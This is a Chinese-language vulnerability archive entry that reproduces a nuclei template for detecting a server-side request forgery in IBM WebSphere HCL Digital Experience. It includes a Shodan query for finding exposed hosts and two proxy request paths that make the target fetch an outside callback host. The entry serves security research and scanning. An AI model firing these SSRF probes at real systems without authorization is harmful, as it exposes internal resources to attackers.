---
title: 'ibm-websphere-ssrf: IBM WebSphere HCL Digital Experience - Server-Side Request Forgery'
cve: ''
severity: 高危
type: ''
vendor: ibm
product: IBM WebSphere HCL Digital Experience
published: '2026-08-18'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ibm/websphere-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/te4W7pEc-B-7dqUDLNQs7Z0EJASfPpfkXNmq9qp5pHB2zrNOet-QMrRdrtoErkfcgpk6Fc6_Iuc1OFINof8StvgGZlJvhGl6MxUf5Z3KzDQeRgi8c0m6lF2ahPgDF-IDZBuuVYvzBSE
references: []
---

# ibm-websphere-ssrf: IBM WebSphere HCL Digital Experience - Server-Side Request Forgery

> 数据来源：[BiuPoC](https://poc.biu.life/ti/te4W7pEc-B-7dqUDLNQs7Z0EJASfPpfkXNmq9qp5pHB2zrNOet-QMrRdrtoErkfcgpk6Fc6_Iuc1OFINof8StvgGZlJvhGl6MxUf5Z3KzDQeRgi8c0m6lF2ahPgDF-IDZBuuVYvzBSE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：IBM WebSphere HCL Digital Experience
- **收录日期**：2026-08-18
- **PoC 状态**：Public

## 描述

IBM WebSphere HCL Digital Experience is vulnerable to server-side request forgery that impacts on-premise deployments and containers.

## PoC

```yaml
id: ibm-websphere-ssrf

info:
  name: IBM WebSphere HCL Digital Experience - Server-Side Request Forgery
  author: pdteam
  severity: high
  description: |
    IBM WebSphere HCL Digital Experience is vulnerable to server-side request forgery that impacts on-premise deployments and containers.
  impact: |
    Successful exploitation of this vulnerability could allow an attacker to bypass security controls, access internal resources, and potentially perform further attacks.
  remediation: |
    Apply the latest security patches or updates provided by IBM to mitigate this vulnerability.
  reference:
    - https://blog.assetnote.io/2021/12/26/chained-ssrf-websphere/
    - https://support.hcltechsw.com/csm?id=kb_article&sysparm_article=KB0095665
    - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2021-27748
  classification:
    cpe: cpe:2.3:a:ibm:websphere:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 3
    shodan-query: http.html:"IBM WebSphere Portal"
    product: websphere
    vendor: ibm
  tags: hcl,ibm,ssrf,websphere,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    host-redirects: true
    max-redirects: 2
    matchers:
      - type: word
        internal: true
        words:
          - "IBM WebSphere Portal"

  - method: GET
    path:
      - '{{BaseURL}}/docpicker/internal_proxy/http/oast.me'
      - '{{BaseURL}}/wps/PA_WCM_Authoring_UI/proxy/http/oast.me'

    host-redirects: true
    max-redirects: 2
    stop-at-first-match: true
    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Interactsh Server"
# digest: 4a0a00473045022100992a83e979962635224910cce7dcfa55a19ff3018f275c06f0ddc88500b1ba5a02201daf0a88758145b9964f862e834814e9be2cfe78d13b34f42345f029e28943a7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_ibm-websphere-ssrf-ibm-websphere-hcl-digital-experience-server-side-request-forgery.yaml`](../../pocs/2026/2026_ibm-websphere-ssrf-ibm-websphere-hcl-digital-experience-server-side-request-forgery.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ibm/websphere-ssrf.yaml
- 无
